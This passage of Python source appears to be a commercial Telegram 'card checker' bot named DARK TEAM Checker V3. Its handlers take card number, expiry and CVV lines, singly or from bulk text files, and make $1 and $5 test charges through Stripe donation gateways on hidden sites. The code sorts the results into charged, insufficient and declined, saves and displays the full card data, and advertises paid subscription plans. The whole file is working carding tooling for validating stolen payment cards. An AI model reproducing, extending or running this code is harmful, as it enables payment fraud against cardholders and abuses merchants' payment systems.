                return {"status": "error", "message": "Cart failed"}
            
            info = get_random_info()
            result = await do_checkout(session, cc, mon, year, cvv, info)
            return result
    except Exception as e:
        return {"status": "error", "message": str(e)[:200]}

async def do_single_gate2_check(bot, chat_id, cc, mon, year, cvv):
    try:
        card_line = f"{cc}|{mon}|{year}|{cvv}"
        response = await gate2_check_card_async(card_line)
        
        if not response:
            return {"status": "error", "message": "Empty response"}
        
        resp_lower = response.lower()
        
        if resp_lower.startswith("charged"):
            return {"status": "charged", "message": response, "order_id": "DONATION_$1"}
        elif "insufficient" in resp_lower:
            return {"status": "declined", "decline_code": "insufficient_funds", "message": response}
        elif resp_lower.startswith("declined"):
            parts = response.split("|")
            dcode = parts[1].strip() if len(parts) > 1 else ""
            msg = parts[2].strip() if len(parts) > 2 else parts[1].strip() if len(parts) > 1 else response
            return {"status": "declined", "decline_code": dcode, "message": msg}
        elif resp_lower.startswith("stripe error"):
            parts = response.split("|")
            msg = parts[-1].strip() if len(parts) > 1 else response
            code = ""
            dcode = ""
            for p in parts:
                if "Code:" in p:
                    code = p.replace("Code:", "").strip()
                if "Decline:" in p:
                    dcode = p.replace("Decline:", "").strip()
            return {"status": "declined", "code": code, "decline_code": dcode, "message": msg}
        else:
            return {"status": "declined", "message": response}
    except Exception as e:
        return {"status": "error", "message": str(e)[:200]}


# ═══════════════════════════════════════════════════════════════════
# 💎 GATE 2: SINGLE CHECK (/st1)
# ═══════════════════════════════════════════════════════════════════

async def st1_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    if not is_authorized(chat_id):
        await update.message.reply_text("🚫 <b>Access Denied!</b>", parse_mode=ParseMode.HTML)
        return
    
    args = update.message.text.split(maxsplit=1)
    if len(args) < 2:
        await update.message.reply_text("❌ <b>Usage:</b> <code>/st1 cc|mm|yy|cvv</code>", parse_mode=ParseMode.HTML)
        return
    
    card_line = args[1].strip()
    if not is_valid_card(card_line):
        await update.message.reply_text("❌ <b>Invalid format!</b> Use: <code>cc|mm|yy|cvv</code>", parse_mode=ParseMode.HTML)
        return
    
    parts = card_line.split("|")
    cc, mon, year, cvv = parts[0], parts[1], parts[2], parts[3]
    brand = get_card_brand(cc)
    
    loading_msg = await update.message.reply_text(
        f"╔═══════════════════════════════╗\n║  🔥 𝗖𝗛𝗘𝗖𝗞𝗜𝗡𝗚 𝗖𝗔𝗥𝗗...\n╚═══════════════════════════════╝\n\n💳 <code>{mask_card(cc)}</code>\n🏷️ {brand}\n💰 Gate: Stripe $1 Donation\n\n⏳ Please wait...\n\n<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>",
        parse_mode=ParseMode.HTML)
    
    try:
        result = await do_single_gate2_check(context.bot, chat_id, cc, mon, year, cvv)
        
        try:
            await loading_msg.delete()
        except:
            pass
        
        if result:
            await gate2_send_response(context.bot, chat_id, cc, mon, year, cvv, result)
        else:
            await send_telegram_message_with_rate_limit(context.bot, chat_id, "❌ <b>Error: No response</b>", parse_mode=ParseMode.HTML)
    except Exception as e:
        try:
            await loading_msg.edit_text(f"❌ <b>Error:</b> {str(e)[:200]}", parse_mode=ParseMode.HTML)
        except:
            pass

async def gate2_send_response(bot, chat_id, cc, mon, year, cvv, result):
    """Premium formatted response for Gate 2"""
    s = result.get("status", "error")
    brand = get_card_brand(cc)
    masked = mask_card(cc)
    bin_info = await lookup_bin_api(cc[:6])
    
    if s == "charged":
        text = f"""<b>✅ 𝐂𝐇𝐀𝐑𝐆𝐄𝐃 $𝟏.𝟎𝟎 💰</b>
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
💳 Card: <code>{cc}|{mon}|{year}|{cvv}</code>
🏷️ Brand: {brand}
💰 Amount: <b>$1.00</b>
🌐 Gateway: Stripe (Donation)
🧾 Site: Hidden
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
🏦 <b>𝗕𝗜𝗡 𝗜𝗡𝗙𝗢:</b>
┣ 🏷️ Brand: <b>{bin_info['brand']}</b>
┣ 💳 Type: <b>{bin_info['type']}</b>
┣ ⭐ Level: <b>{bin_info['level']}</b>
┣ 🏦 Bank: <b>{bin_info['bank']}</b>
┣ {bin_info.get('country_emoji', '🏳️')} Country: <b>{bin_info['country']}</b>
┣ 💰 Currency: <b>{bin_info.get('currency', 'USD')}</b>
┗ 💳 Prepaid: <b>{bin_info.get('prepaid', 'N/A')}</b>
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>"""
        save_charged(cc, mon, year, cvv, "DONATION", "$1.00")
    else:
        dcode = result.get("decline_code", "") or result.get("code", "")
        msg = result.get("message", "Unknown")
        decline_info = get_decline_info(dcode, msg)
        
        text = f"""<b>{decline_info['icon']} {decline_info['title']}</b>
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
💳 Card: <code>{cc}|{mon}|{year}|{cvv}</code>
🏷️ Brand: {brand}
❌ Reason: {decline_info['reason']}
🔑 Code: <code>{dcode if dcode else 'N/A'}</code>
🌐 Gateway: Stripe $1 Donation
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
🏦 <b>𝗕𝗜𝗡 𝗜𝗡𝗙𝗢:</b>
┣ 🏷️ Brand: <b>{bin_info['brand']}</b>
┣ 💳 Type: <b>{bin_info['type']}</b>
┣ ⭐ Level: <b>{bin_info['level']}</b>
┣ 🏦 Bank: <b>{bin_info['bank']}</b>
┣ {bin_info.get('country_emoji', '🏳️')} Country: <b>{bin_info['country']}</b>
┣ 💰 Currency: <b>{bin_info.get('currency', 'USD')}</b>
┗ 💳 Prepaid: <b>{bin_info.get('prepaid', 'N/A')}</b>
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>"""
        
        if decline_info["type"] == "INSUFFICIENT":
            save_insufficient(cc, mon, year, cvv, msg)
    
    if len(text) > 4096:
        text = text[:4090] + "...</code>"
    
    sent_msg = await send_telegram_message_with_rate_limit(bot, chat_id, text, parse_mode=ParseMode.HTML)
    
    if s == "charged" and sent_msg:
        try:
            await bot.pin_chat_message(chat_id=chat_id, message_id=sent_msg.message_id, disable_notification=True)
        except:
            pass

# ═══════════════════════════════════════════════════════════════════
# 💎 GATE 2: MASS CHECK (/stmf)
# ═══════════════════════════════════════════════════════════════════

async def stmf_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    if not is_authorized(chat_id):
        await update.message.reply_text("🚫 <b>Access Denied!</b>", parse_mode=ParseMode.HTML)
        return
    
    state = get_user_state(chat_id)
    if state["checking_active"]:
        await update.message.reply_text("⚠️ <b>Already checking!</b> Use /stop first.", parse_mode=ParseMode.HTML)
        return
    
    if not update.message.reply_to_message or not update.message.reply_to_message.document:
        await update.message.reply_text("❌ <b>Reply to a .txt file with /stmf</b>", parse_mode=ParseMode.HTML)
        return
    
    doc = update.message.reply_to_message.document
    if not doc.file_name.endswith('.txt'):
        await update.message.reply_text("❌ <b>Only .txt files!</b>", parse_mode=ParseMode.HTML)
        return
    
    file = await context.bot.get_file(doc.file_id)
    file_bytes = await file.download_as_bytearray()
    content = file_bytes.decode("utf-8", errors="ignore")
    lines = [l.strip() for l in content.splitlines() if l.strip()]
    
    valid_cards = [l for l in lines if is_valid_card(l)]
    invalid_count = len(lines) - len(valid_cards)
    
    if not valid_cards:
        await update.message.reply_text("❌ <b>No valid cards found!</b>", parse_mode=ParseMode.HTML)
        return
    
    state = reset_user_state(chat_id)
    state["checking_active"] = True
    state["start_time"] = datetime.now()
    state["stats"]["total"] = len(valid_cards)
    state["stats"]["skipped"] = invalid_count
    
    dashboard_msg = await update.message.reply_text("🔥 <b>Initializing Gate 2 Mass Check...</b>", parse_mode=ParseMode.HTML)
    state["dashboard_msg_id"] = dashboard_msg.message_id
    
    await update_live_dashboard(context.bot, chat_id, dashboard_msg.message_id, state, status_text="Starting Gate 2...")
    
    asyncio.create_task(mass_check_loop(context.bot, chat_id, valid_cards, "gate2"))

# ═══════════════════════════════════════════════════════════════════
# 💎 CALLBACK QUERY HANDLER
# ═══════════════════════════════════════════════════════════════════

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    data = query.data
    chat_id = query.message.chat_id
    
    if data.startswith("stop_check_"):
        target_id = int(data.replace("stop_check_", ""))
        if chat_id == target_id or is_owner(chat_id):
            state = get_user_state(target_id)
            state["stop_requested"] = True
            await query.answer("🛑 Stop requested!")
        else:
            await query.answer("❌ Not your session!")
    
    elif data.startswith("refresh_dashboard_"):
        target_id = int(data.replace("refresh_dashboard_", ""))
        state = get_user_state(target_id)
        if state["dashboard_msg_id"]:
            await update_live_dashboard(context.bot, chat_id, state["dashboard_msg_id"], state, status_text="🔄 Refreshed!")
            await query.answer("✅ Refreshed!")
    
    elif data.startswith("show_charged_"):
        target_id = int(data.replace("show_charged_", ""))
        state = get_user_state(target_id)
        if state["charged_cards"]:
            cards_text = "\n".join([f"✅ <code>{c}</code>" for c in state["charged_cards"][-20:]])
            text = f"╔═══════════════════════════════╗\n║  ✅ 𝗖𝗛𝗔𝗥𝗚𝗘𝗗 𝗖𝗔𝗥𝗗𝗦\n╚═══════════════════════════════╝\n\n{cards_text}\n\n📊 Total: <b>{len(state['charged_cards'])}</b>\n\n<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>"
            await send_telegram_message_with_rate_limit(context.bot, chat_id, text, parse_mode=ParseMode.HTML)
        else:
            await query.answer("❌ No charged cards yet!")
    
    elif data.startswith("show_insufficient_"):
        target_id = int(data.replace("show_insufficient_", ""))
        state = get_user_state(target_id)
        if state["insufficient_cards"]:
            cards_text = "\n".join([f"💸 <code>{c}</code>" for c in state["insufficient_cards"][-20:]])
            text = f"╔═══════════════════════════════╗\n║  💸 𝗜𝗡𝗦𝗨𝗙𝗙𝗜𝗖𝗜𝗘𝗡𝗧 𝗖𝗔𝗥𝗗𝗦\n╚═══════════════════════════════╝\n\n{cards_text}\n\n📊 Total: <b>{len(state['insufficient_cards'])}</b>\n\n<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>"
            await send_telegram_message_with_rate_limit(context.bot, chat_id, text, parse_mode=ParseMode.HTML)
        else:
            await query.answer("❌ No insufficient cards yet!")
    
    elif data.startswith("show_declined_"):
        target_id = int(data.replace("show_declined_", ""))
        state = get_user_state(target_id)
        if state["declined_cards"]:
            cards_text = "\n".join([f"❌ <code>{c}</code>" for c in state["declined_cards"][-20:]])
            text = f"╔═══════════════════════════════╗\n║  ❌ 𝗗𝗘𝗖𝗟𝗜𝗡𝗘𝗗 𝗖𝗔𝗥𝗗𝗦\n╚═══════════════════════════════╝\n\n{cards_text}\n\n📊 Total: <b>{len(state['declined_cards'])}</b>\n\n<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>"
            await send_telegram_message_with_rate_limit(context.bot, chat_id, text, parse_mode=ParseMode.HTML)
        else:
            await query.answer("❌ No declined cards yet!")
    
    elif data.startswith("show_full_stats_"):
        target_id = int(data.replace("show_full_stats_", ""))
        state = get_user_state(target_id)
        stats = state["stats"]
        text = f"""╔═══════════════════════════════╗
║  📊 𝗙𝗨𝗟𝗟 𝗦𝗧𝗔𝗧𝗜𝗦𝗧𝗜𝗖𝗦
╚═══════════════════════════════╝

✅ Charged: <b>{stats['charged']}</b>
💸 Insufficient: <b>{stats['insufficient']}</b>
❌ Declined: <b>{stats['declined']}</b>
📋 Total Checked: <b>{stats['checked']}</b>
📦 Total Cards: <b>{stats['total']}</b>
⚠️ Skipped: <b>{stats.get('skipped', 0)}</b>

🎯 Hit Rate: <b>{get_success_rate(stats):.1f}%</b>
💰 Live Rate: <b>{get_live_rate(stats):.1f}%</b>

<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>"""
        await send_telegram_message_with_rate_limit(context.bot, chat_id, text, parse_mode=ParseMode.HTML)
    
    elif data == "show_gates":
        text = """╔═══════════════════════════════════╗
║  ⚡ 𝗔𝗩𝗔𝗜𝗟𝗔𝗕𝗟𝗘 𝗚𝗔𝗧𝗘𝗪𝗔𝗬𝗦
╚═══════════════════════════════════╝

┌──「 ⚡ 𝗚𝗔𝗧𝗘 𝟭 」──┐
│ 💰 Amount: $5.44
│ 🌐 Type: Stripe UPE
│ ⤷ 🏪 Site: Hidden
│ 📝 Commands: /chk, /mass
│ 🟢 Status: Active
└━━━━━━━━━━━━━━━━━━━━━━━━┘

┌──「 🔥 𝗚𝗔𝗧𝗘 𝟮 」──┐
│ 💰 Amount: $1.00
│ 🌐 Type: Stripe (GiveWP)
│ ⤷ 🏪 Site: Hidden
│ 📝 Commands: /st1, /stmf
│ 🟢 Status: Active
└━━━━━━━━━━━━━━━━━━━━━━━━┘

<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>"""
        await send_telegram_message_with_rate_limit(context.bot, chat_id, text, parse_mode=ParseMode.HTML)
    
    elif data == "show_stats":
        state = get_user_state(chat_id)
        stats = state["stats"]
        uptime = get_uptime()
        text = f"""╔═══════════════════════════════════╗
║  📊 𝗦𝗧𝗔𝗧𝗜𝗦𝗧𝗜𝗖𝗦
╚═══════════════════════════════════╝

✅ Charged: <b>{stats['charged']}</b>
💸 Insufficient: <b>{stats['insufficient']}</b>
❌ Declined: <b>{stats['declined']}</b>
📋 Total: <b>{stats['checked']}</b>
⏱ Uptime: <b>{uptime}</b>

<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>"""
        await send_telegram_message_with_rate_limit(context.bot, chat_id, text, parse_mode=ParseMode.HTML)
    
    elif data == "show_help":
        text = """╔═══════════════════════════════════╗
║  ℹ️ 𝗤𝗨𝗜𝗖𝗞 𝗛𝗘𝗟𝗣
╚═══════════════════════════════════╝

⚡ /chk cc|mm|yy|cvv ━ Single $5
📦 /mass (reply .txt) ━ Mass $5
🔥 /st1 cc|mm|yy|cvv ━ Single $1
📦 /stmf (reply .txt) ━ Mass $1
🔍 /bin 457173 ━ BIN Lookup
🛑 /stop ━ Stop Check
📊 /stats ━ Statistics

Use /help for full menu.

<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>"""
        await send_telegram_message_with_rate_limit(context.bot, chat_id, text, parse_mode=ParseMode.HTML)
    
    elif data == "show_plans":
        text = """╔═══════════════════════════════════╗
║  💰 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗣𝗟𝗔𝗡𝗦
╚═══════════════════════════════════╝

┌──「 💎 𝗣𝗟𝗔𝗡𝗦 」──┐
│ ⤷ ⏱ 1 Day   ━  ₹30
│ ⤷ ⏱ 5 Days  ━  ₹80
│ ⤷ ⏱ 15 Days ━  ₹150
│ ⤷ ⏱ 30 Days ━  ₹300
└━━━━━━━━━━━━━━━━━━━━━━━━┘

┌──「 ✨ 𝗙𝗘𝗔𝗧𝗨𝗥𝗘𝗦 」──┐
│ ⤷ ⚡ Multi-Gateway Access
│ ⤷ 🔥 Async Fast Engine
│ ⤷ 🛡️ Anti-Flood Protection
│ ⤷ 📊 Live Dashboard
│ ⤷ 💎 Premium Support
└━━━━━━━━━━━━━━━━━━━━━━━━┘

📩 Contact: @Thakorri

<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>"""
        await send_telegram_message_with_rate_limit(context.bot, chat_id, text, parse_mode=ParseMode.HTML)
    
    elif data == "mode_bin":
        await query.answer("Send /bin <6 digits> to lookup!")

# ═══════════════════════════════════════════════════════════════════
# 💎 MAIN FUNCTION
# ═══════════════════════════════════════════════════════════════════

def main():
    load_permissions()
    
    print("""
╔═══════════════════════════════════════════════════════════╗
║                                                           ║
║   💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 𝗖𝗛𝗘𝗖𝗞𝗘𝗥 𝗩𝟯.𝟬 𝗣𝗥𝗘𝗠𝗜𝗨𝗠              ║
║                                                           ║
║   ⚡ Multi-Gateway | 🛡️ Anti-Flood | 🔥 Async Engine    ║
║                                                           ║
╚═══════════════════════════════════════════════════════════╝
    """)
    print(f"[+] Bot Token: {BOT_TOKEN[:20]}...")
    print(f"[+] Owner ID: {OWNER_ID}")
    print(f"[+] Allowed Users: {len(allowed_users)}")
    print(f"[+] Gate 1: Stripe $5 (Hidden)")
    print(f"[+] Gate 2: Stripe $1 (Hidden)")
    print(f"[+] Anti-Flood: Active")
    print(f"[+] Starting bot...")
    
    app = Application.builder().token(BOT_TOKEN).read_timeout(30).write_timeout(30).connect_timeout(30).pool_timeout(30).concurrent_updates(True).build()
    
    # Command handlers
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("help", help_command))
    app.add_handler(CommandHandler("stats", stats_command))
    app.add_handler(CommandHandler("bin", bin_command))
    app.add_handler(CommandHandler("stop", stop_command))
    app.add_handler(CommandHandler("chk", chk_command))
    app.add_handler(CommandHandler("mass", mass_command))
    app.add_handler(CommandHandler("st1", st1_command))
    app.add_handler(CommandHandler("stmf", stmf_command))
    app.add_handler(CommandHandler("permission", permission_command))
    app.add_handler(CommandHandler("remove", remove_command))
    app.add_handler(CommandHandler("users", users_command))
    
    # Callback handler
    app.add_handler(CallbackQueryHandler(button_callback))
    
    print("[✓] Bot started successfully!")
    print("[✓] All handlers registered!")
    print("[✓] Waiting for messages...\n")
    
    app.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    main()
